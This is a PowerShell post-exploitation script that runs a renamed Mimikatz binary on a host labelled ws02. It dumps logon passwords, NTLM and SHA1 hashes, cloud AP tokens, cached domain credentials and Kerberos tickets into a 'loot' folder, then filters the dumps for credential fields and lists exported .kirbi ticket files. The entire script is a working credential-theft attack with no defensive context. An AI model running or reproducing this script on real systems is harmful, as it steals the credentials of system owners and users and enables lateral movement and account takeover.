$ErrorActionPreference='Continue'
$M='C:\Temp\loot\ws02\mimi'
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" 2>&1 | Out-File -Encoding utf8 "$M\logon.txt"; "LG=" + (Get-Item "$M\logon.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::cloudap" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cloudap.txt"; "CP=" + (Get-Item "$M\cloudap.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "lsadump::cache" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cache.txt"; "CA=" + (Get-Item "$M\cache.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::tickets /export" "exit" 2>&1 | Out-File -Encoding utf8 "$M\tickets.txt"; "TK=" + (Get-Item "$M\tickets.txt").Length
"=== LOGON"; (Get-Content "$M\logon.txt" | Select-String 'Authentication Id|User Name|Domain|NTLM|Password|SHA1|DPAPI|Logon Server') | % { $_.Line } | Select -First 120
"=== CACHE"; (Get-Content "$M\cache.txt" | Select-String 'mscache|Domain|User') | % { $_.Line } | Select -First 40
"=== KTICK"; (Get-Content "$M\tickets.txt" | Select-String 'User|Domain|Server|Export') | % { $_.Line } | Select -First 30
"=== KIRBI"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
